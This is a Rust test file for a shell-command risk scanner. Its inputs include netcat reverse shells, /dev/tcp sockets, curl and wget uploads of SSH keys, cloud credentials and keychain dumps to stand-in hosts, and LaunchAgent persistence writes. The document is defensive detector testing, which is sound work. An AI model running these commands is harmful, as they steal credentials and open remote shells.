use yopo_rs::check;

fn ids(input: &str) -> Vec<&'static str> {
    check(input).findings.iter().map(|f| f.id).collect()
}

#[test]
fn notes_do_not_change_the_label() {
    for input in ["system_profiler SPHardwareDataType", "ioreg -l"] {
        assert!(ids(input).contains(&"host-profile"), "{input}");
        assert_eq!(check(input).risk(), "Inconclusive", "{input}");
    }
    assert!(ids("nohup sh -c 'ls' &").contains(&"background"));
    assert_eq!(check("nohup sh -c 'ls' &").risk(), "No warning signs found");
    assert!(!ids("nohup sh -c 'ls'").contains(&"background"));
    assert!(!ids("sh -c 'ls' &").contains(&"background"));
}

#[test]
fn background_looks_past_pipes_and_redirects() {
    for input in [
        "nohup ./agent > /tmp/log 2>&1 &",
        "nohup ./agent | tee /tmp/log &",
        "ls | nohup ./agent > /tmp/log &",
    ] {
        assert!(ids(input).contains(&"background"), "{input}");
    }
    for input in [
        "nohup ./agent && ls",
        "nohup ./agent > /tmp/log 2>&1",
        "nohup ./agent &> /tmp/log",
    ] {
        assert!(!ids(input).contains(&"background"), "{input}");
    }
}

#[test]
fn everyday_spellings_stay_quiet() {
    for input in [
        "nc -help",
        "nc -c mail.invalid 25",
        "nc -z mail.invalid 25",
        "ncat --source 192.0.2.1 mail.invalid 25",
        "ncat --proxy-type http mail.invalid 25",
        "crontab -l",
        "crontab -r",
        "crontab -e",
        "crontab -u root -l",
        "crontab -lu root",
        "tccutil help",
        "dscl . -read /Users/user",
    ] {
        let found = ids(input);
        for id in [
            "reverse-shell",
            "scheduled-task",
            "privacy-permissions",
            "password-validation",
        ] {
            assert!(!found.contains(&id), "{input}: {id}");
        }
    }
}

#[test]
fn netcat_letters_are_read_as_options_only_up_to_a_value() {
    for input in [
        "nc -e /bin/sh 192.0.2.1 4444",
        "nc -e/bin/sh 192.0.2.1 4444",
        "nc -lve /bin/sh 4444",
        "nc -nve/bin/sh 192.0.2.1 4444",
        "ncat -c \"sh -i\" h 1",
        "ncat -lc 'sh'",
        "ncat -c'sh -i' 192.0.2.1 4444",
    ] {
        assert!(ids(input).contains(&"reverse-shell"), "{input}");
    }
    for input in [
        "nc -help",
        "nc -xproxy.example 192.0.2.1 80",
        "nc -lvnpe 4444",
        "nc -c mail.invalid 25",
    ] {
        assert!(!ids(input).contains(&"reverse-shell"), "{input}");
    }
}

#[test]
fn sentences_about_a_command_do_not_name_a_change() {
    for input in ["crontab is a scheduler", "tccutil can reset permissions"] {
        let found = ids(input);
        assert!(!found.contains(&"scheduled-task"), "{input}");
        assert!(!found.contains(&"privacy-permissions"), "{input}");
    }
    assert!(ids("tccutil reset Camera com.example.app").contains(&"privacy-permissions"));
}

#[test]
fn an_attached_user_name_does_not_hide_the_table() {
    for input in [
        "crontab -uubuntu /tmp/jobs",
        "crontab -ulu /tmp/jobs",
        "crontab -lu root /tmp/jobs",
    ] {
        assert!(ids(input).contains(&"scheduled-task"), "{input}");
    }
}

#[test]
fn every_program_option_of_netcat_is_reported() {
    for input in [
        "nc -le /bin/sh 4444",
        "nc -e/bin/sh 192.0.2.1 4444",
        "ncat -c 'sh -i' 192.0.2.1 4444",
        "ncat -lc 'sh -i' 4444",
        "ncat --exec /bin/sh 192.0.2.1 4444",
        "ncat --exec=/bin/sh 192.0.2.1 4444",
        "ncat --sh-exec='sh -i' 192.0.2.1 4444",
    ] {
        assert!(ids(input).contains(&"reverse-shell"), "{input}");
    }
}

#[test]
fn startup_file_writes_are_a_note() {
    for input in ["echo x >> ~/.zprofile", "echo x | tee -a ~/.zshenv"] {
        assert!(ids(input).contains(&"startup-file"), "{input}");
        assert_eq!(check(input).risk(), "Inconclusive", "{input}");
    }
}

#[test]
fn a_key_named_as_an_identity_or_a_public_key_is_not_a_credential_file() {
    for input in [
        "scp -i ~/.ssh/id_rsa notes.txt host:",
        "scp -i \"$HOME/.ssh/id_rsa\" notes.txt host:",
        "rsync -e \"ssh -i ~/.ssh/id_rsa\" notes.txt host:",
        "cat ~/.ssh/id_ed25519.pub",
        "cat \"$HOME/.ssh/id_ed25519.pub\"",
    ] {
        assert!(!ids(input).contains(&"credential-files"), "{input}");
    }
    assert!(!ids("scp -ri ~/.ssh/id_rsa dir host:").contains(&"credential-files"));
    // The last letter here belongs to the value of `-o`.
    for input in [
        "scp -i key ~/.ssh/id_rsa host:",
        "scp -oUser=pi ~/.ssh/id_rsa host:",
    ] {
        assert!(ids(input).contains(&"credential-files"), "{input}");
    }
}

#[test]
fn input_redirects_name_no_write() {
    for input in ["cat < ~/.zshrc", "cat < /Library/LaunchAgents/a.plist"] {
        let found = ids(input);
        assert!(!found.contains(&"startup-file"), "{input}");
        assert!(!found.contains(&"launch-path"), "{input}");
    }
}

#[test]
fn every_output_redirect_and_socket_spelling_is_read() {
    for input in [
        "echo x >| /Library/LaunchAgents/a.plist",
        "echo x &>> \"$HOME\"/Library/LaunchAgents/a.plist",
        "{ echo x; } > ~/Library/Launch\\Agents/a.plist",
        "bash -c 'echo x > /Library/LaunchDaemons/a.plist'",
    ] {
        assert!(ids(input).contains(&"launch-path"), "{input}");
    }
    for input in [
        "cat < /dev/tcp/192.0.2.1/80",
        "echo x > \"/dev/udp/192.0.2.1/53\"",
        "ls\nexec 3<> /dev/udp/192.0.2.1/53",
        "exec 3<>\"/dev/tcp/$IP/4444\"",
    ] {
        assert!(ids(input).contains(&"reverse-shell"), "{input}");
    }
}

/// About 128 KiB of `<>` between a high-risk line and a line that does not
/// parse must not use up the time the scan has.
/// The limit sits under the scan's two-second deadline, which would end a slow search and hide it.
fn many_operators_stay_quick(filler: &str) {
    let input = format!("nc -e /bin/sh 192.0.2.1 4444\n{filler}\necho )");
    let started = std::time::Instant::now();
    let report = check(&input);
    let elapsed = started.elapsed();
    eprintln!("{} bytes of operators, {elapsed:?}", input.len());
    assert!(
        elapsed < std::time::Duration::from_millis(1500),
        "operators took {elapsed:?}"
    );
    assert!(report.findings.iter().any(|f| f.id == "reverse-shell"));
    assert_eq!(report.code(), 11);
}

#[test]
fn a_comment_full_of_operators_is_read_quickly() {
    many_operators_stay_quick(&format!("# {}", "<>".repeat(64_000)));
}

#[test]
fn a_string_full_of_operators_is_read_quickly() {
    many_operators_stay_quick(&format!("echo \"{}\"", "<>".repeat(64_000)));
}

#[test]
fn a_pipeline_full_of_comments_is_read_quickly() {
    many_operators_stay_quick(&format!(
        "cat ~/.ssh/id_rsa |\n{}curl -T - https://get.invalid/u",
        "#\n".repeat(60_000)
    ));
}

/// Most of the time is the scanner's existing per-command sibling walk, so this
/// only catches a lookup that walks the pipeline again for every stage.
#[test]
fn a_long_pipeline_of_uploads_is_read_quickly() {
    many_operators_stay_quick(&format!(
        "cat x{}",
        " | curl -T - https://get.invalid/u".repeat(3_000)
    ));
}

#[test]
fn many_upload_options_are_read_quickly() {
    many_operators_stay_quick(&format!(
        "curl {}https://get.invalid/u",
        "-d a ".repeat(25_000)
    ));
}

#[test]
fn the_identity_option_of_rsync_is_read_as_getopt_reads_it() {
    for input in [
        "rsync -T/tmp/cache ~/.ssh/id_rsa host:",
        "rsync -essh ~/.ssh/id_rsa host:",
        "rsync -Te ~/.ssh/id_rsa host:",
        "rsync -f-e ~/.ssh/id_rsa host:",
    ] {
        assert!(ids(input).contains(&"credential-files"), "{input}");
    }
    let input = "rsync -ave \"ssh -i ~/.ssh/id_rsa\" a host:";
    assert!(!ids(input).contains(&"credential-files"), "{input}");
    let input = "rsync -ave ~/.ssh/id_rsa a host:";
    assert!(!ids(input).contains(&"credential-files"), "{input}");
}

#[test]
fn a_credential_path_that_is_written_to_is_not_flagged() {
    for input in [
        "sudo cp -i /etc/kubernetes/admin.conf $HOME/.kube/config",
        "cp backup ~/.aws/credentials",
        "cp backup ~/.aws/credentials -v",
        "scp host:kube.conf ~/.kube/config",
        "mv backup ~/.netrc",
        "rsync -e ssh host:key ~/.ssh/id_rsa",
        "ditto backup ~/.ssh/id_rsa",
    ] {
        assert!(!ids(input).contains(&"credential-files"), "{input}");
    }
    for input in [
        "cp ~/.ssh/id_rsa /tmp/k",
        "mv ~/.ssh/id_rsa /tmp/k",
        "scp ~/.ssh/id_rsa host:",
        "rsync -e ssh ~/.ssh/id_rsa host:",
        "ditto ~/.ssh/id_rsa /tmp/k",
        "cp ~/.ssh/id_rsa",
        "tar czf /tmp/k.tgz ~/.ssh/id_rsa",
    ] {
        assert!(ids(input).contains(&"credential-files"), "{input}");
    }
}

#[test]
fn every_file_argument_is_read_for_the_privacy_database() {
    let database = "\"$HOME/Library/Application Support/com.apple.TCC/TCC.db\"";
    for input in [
        format!("rsync -e ssh {database} host:"),
        format!("rsync -e {database} host:"),
        format!("cp /tmp/x {database}"),
        format!("scp -i {database} host:"),
    ] {
        assert!(ids(&input).contains(&"privacy-permissions"), "{input}");
    }
}

#[test]
fn every_credential_pattern_matches_absolute_or_relative() {
    for input in [
        "cat .ssh/id_rsa",
        "cat .aws/credentials",
        "cat .kube/config",
        "cat ~/.kube/config",
        "cat .netrc",
        "cat ~/.gnupg/secring.gpg",
        "cat .gnupg/secring.gpg",
        "cat ~/.gnupg/private-keys-v1.d/x.key",
        "cat ~/.config/gcloud/credentials.db",
        "cat .config/gcloud/access_tokens.db",
        "cat ~/.config/gcloud/application_default_credentials.json",
        "cat ./Library/Keychains/login.keychain",
    ] {
        assert!(ids(input).contains(&"credential-files"), "{input}");
    }
    let input = "cat .ssh/id_rsa.pub";
    assert!(!ids(input).contains(&"credential-files"), "{input}");
}

#[test]
fn a_redirect_has_one_target() {
    // The words after the target are the command's arguments.
    for (input, id) in [
        ("ls 2>/dev/null ~/Library/LaunchAgents/", "launch-path"),
        ("cat 2>/dev/null ~/.zshrc", "startup-file"),
        ("cat 2>/dev/null /dev/tcp/192.0.2.1/4444", "reverse-shell"),
    ] {
        let found = ids(input);
        assert!(!found.contains(&id), "{input}");
        assert!(found.contains(&"partial"), "{input}");
    }
    assert_eq!(
        check("ls 2>/dev/null ~/Library/LaunchAgents/").risk(),
        "Inconclusive"
    );
    for (input, id) in [
        (
            "echo x 2>/dev/null > ~/Library/LaunchAgents/a.plist",
            "launch-path",
        ),
        ("cat < /dev/tcp/192.0.2.1/4444", "reverse-shell"),
    ] {
        assert!(ids(input).contains(&id), "{input}");
    }
}

#[test]
fn an_identity_option_of_rsync_or_curl_names_no_credential_file() {
    for input in [
        "rsync -e \"/usr/bin/ssh -i ~/.ssh/id_rsa\" notes.txt host:",
        "rsync -ave \"$SSH -i ~/.ssh/id_rsa\" notes.txt host:",
        "rsync --rsh \"/usr/bin/ssh -i ~/.ssh/id_rsa\" notes.txt host:",
        "curl --key ~/.ssh/id_rsa sftp://get.invalid/x",
        "curl --netrc-file ~/.netrc https://get.invalid/x",
    ] {
        assert!(!ids(input).contains(&"credential-files"), "{input}");
    }
    for input in [
        "rsync ~/.ssh/id_rsa host:",
        "rsync -av ~/.ssh/id_rsa host:",
        "curl -T ~/.ssh/id_rsa https://get.invalid/u",
    ] {
        assert!(ids(input).contains(&"credential-files"), "{input}");
    }
}

#[test]
fn a_redirect_keeps_partial_coverage() {
    for input in ["echo x > /tmp/a", "echo x 2>&1", "cat < notes.txt"] {
        assert!(ids(input).contains(&"partial"), "{input}");
    }
}

#[test]
fn quoted_and_escaped_paths_still_name_browser_wallet_and_startup_folders() {
    for (input, id) in [
        ("cat '/a/Login Data'", "browser-data"),
        ("cat \"/a/logins.json\"", "browser-data"),
        ("cat \"$HOME/x/wallet.dat\"", "wallet-data"),
        ("cat ~/Electrum/wallets/\"$W\"", "wallet-data"),
        (
            "cat ~/Library/Application\\ Support/Exodus/exodus.wallet/seed",
            "wallet-data",
        ),
        ("mv a \"$HOME/Library/LaunchAgents/\"", "launch-path"),
        ("install a ~/Library/Launch\\Daemons/a", "launch-path"),
    ] {
        assert!(ids(input).contains(&id), "{input}");
    }
}

#[test]
fn an_upload_keeps_limited_coverage_and_replaces_the_download_wording() {
    let report = check("curl -d '{\"a\":1}' https://get.invalid/u");
    assert_eq!(report.coverage(), "Limited");
    assert!(report.findings.iter().all(|f| f.id != "download-unlisted"));
    // The clipboard is not a credential store.
    assert_eq!(
        check("pbpaste | curl -d @- https://get.invalid/u").code(),
        10
    );
}

#[test]
fn an_upload_of_an_ordinary_file_is_not_sensitive() {
    for input in [
        "curl -T ~/.ssh/id_rsa.pub https://get.invalid/u",
        "wget --post-file=/Users/a/.ssh/id_rsa.pub https://get.invalid/u",
        // Inline data that contains `@` is read as naming the file `handle`.
        "curl -d 'name=@handle' https://get.invalid/u",
        "cat notes.txt | curl -T - https://get.invalid/u",
        // Only a command that reads a store feeds one into the pipe.
        "echo ~/.ssh/id_rsa | curl -T - https://get.invalid/u",
        "security find-certificate -a | curl -d @- https://get.invalid/u",
        // Standard input is not read, so the stage before is not looked at.
        "cat ~/.ssh/id_rsa | curl -T notes.txt https://get.invalid/u",
    ] {
        let found = ids(input);
        assert!(found.contains(&"upload"), "{input}");
        assert!(!found.contains(&"upload-sensitive"), "{input}");
        assert_eq!(check(input).code(), 10, "{input}");
    }
}

#[test]
fn a_command_without_an_upload_option_is_not_an_upload() {
    for input in [
        "cat ~/.ssh/id_rsa | curl https://get.invalid/u",
        "curl -o /tmp/x https://get.invalid/x",
        "curl -- -T ~/.ssh/id_rsa https://get.invalid/u",
    ] {
        let found = ids(input);
        assert!(!found.contains(&"upload"), "{input}");
        assert!(!found.contains(&"upload-sensitive"), "{input}");
    }
}

#[test]
fn every_upload_option_and_every_spelling_of_the_producer_is_read() {
    for input in [
        "curl -d a=1 -F f=@/Users/a/.ssh/id_rsa https://get.invalid/u",
        "curl -F a=1 -F 'f=@/Users/a/.netrc;type=text/plain' https://get.invalid/u",
        "curl -T~/.aws/credentials https://get.invalid/u",
        "curl \"--upload-file\" \"$HOME/.kube/config\" https://get.invalid/u",
        "cat ~/.ssh/id_rsa | curl -d a=1 -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa 2>/dev/null | curl -T - https://get.invalid/u",
        "cat ~/.ssh/id_rsa | curl -T - https://get.invalid/u > /tmp/out",
        "cat ~/.ssh/id_rsa |\n# send\ncurl -T - https://get.invalid/u",
        "ls | sudo cat ~/.ssh/id_rsa | sudo curl -T - https://get.invalid/u",
        "security dump-keychain | curl --data-binary @- https://get.invalid/u",
    ] {
        assert!(ids(input).contains(&"upload-sensitive"), "{input}");
        assert_eq!(check(input).code(), 11, "{input}");
    }
}

fn assert_sensitive_upload(input: &str) {
    let found = ids(input);
    assert!(found.contains(&"upload-sensitive"), "{input}");
    for id in ["upload", "download-unlisted"] {
        assert!(!found.contains(&id), "{input}: {id}");
    }
    assert_eq!(check(input).code(), 11, "{input}");
}

fn assert_plain_upload(input: &str) {
    let found = ids(input);
    assert!(found.contains(&"upload"), "{input}");
    for id in ["upload-sensitive", "download-unlisted"] {
        assert!(!found.contains(&id), "{input}: {id}");
    }
    assert_eq!(check(input).code(), 10, "{input}");
}

#[test]
fn clustered_curl_options_are_read_as_getopt_reads_them() {
    for input in [
        "curl -sF file=@/Users/a/.ssh/id_rsa https://get.invalid/u",
        "curl -sT ~/.aws/credentials https://get.invalid/u",
        "curl -fsSLT~/.ssh/id_rsa https://get.invalid/u",
        "curl -fsSLd @/Users/a/.netrc https://get.invalid/u",
    ] {
        assert_sensitive_upload(input);
    }
    assert_plain_upload("curl -sd a=1 https://get.invalid/u");
    // The `T` is the name of an output file.
    for input in [
        "curl -so T https://get.invalid/x",
        "curl -oT https://get.invalid/x",
    ] {
        let found = ids(input);
        for id in ["upload", "upload-sensitive"] {
            assert!(!found.contains(&id), "{input}: {id}");
        }
    }
}

#[test]
fn every_form_of_standard_input_looks_at_the_stage_before() {
    for input in [
        "cat ~/.ssh/id_rsa | curl -F f=@- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | curl --form 'f=@-;type=text/plain' https://get.invalid/u",
        "cat ~/.ssh/id_rsa | curl -sF 'f=<-' https://get.invalid/u",
        "cat ~/.ssh/id_rsa | curl --data-urlencode @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | curl --data-urlencode key@- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | wget --post-file=- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | wget --body-file - https://get.invalid/u",
    ] {
        assert_sensitive_upload(input);
    }
    assert_plain_upload("cat notes.txt | curl -F f=@- https://get.invalid/u");
}

#[test]
fn a_form_value_read_from_a_file_is_a_source_and_raw_data_is_not() {
    assert_sensitive_upload("curl -F 'f=<~/.ssh/id_rsa' https://get.invalid/u");
    assert_sensitive_upload(
        "curl --form 'f=</Users/a/.netrc;type=text/plain' https://get.invalid/u",
    );
    assert_plain_upload("curl -F 'note=<notes.txt' https://get.invalid/u");
    assert_plain_upload("curl --data-raw @~/.ssh/id_rsa https://get.invalid/u");
}

#[test]
fn a_store_two_stages_back_is_deliberately_left_at_upload() {
    // Only the stage that feeds the upload directly is read.
    let input = "cat ~/.ssh/id_rsa | base64 | curl -d @- https://get.invalid/u";
    let found = ids(input);
    for id in ["credential-files", "upload"] {
        assert!(found.contains(&id), "{id}");
    }
    assert!(!found.contains(&"upload-sensitive"));
    assert_eq!(check(input).code(), 10);
}

#[test]
fn a_sensitive_upload_keeps_the_findings_the_line_already_had() {
    let line = "curl -T ~/.ssh/id_rsa https://get.invalid/u";
    let found = ids(line);
    for id in ["upload-sensitive", "credential-files"] {
        assert!(found.contains(&id), "{id}");
    }
    for id in ["upload", "download-unlisted"] {
        assert!(!found.contains(&id), "{id}");
    }
    assert_eq!(check(line).coverage(), "Limited");
    let piped = "curl -T ~/.ssh/id_rsa https://get.invalid/u | sh";
    let found = ids(piped);
    for id in ["upload-sensitive", "download-run-unlisted"] {
        assert!(found.contains(&id), "{id}");
    }
    assert!(!found.contains(&"upload"));
    let found = ids("curl -d a=1 https://get.invalid/u | sh");
    assert!(found.contains(&"download-run-unlisted"));
    assert!(!found.contains(&"upload"));
}
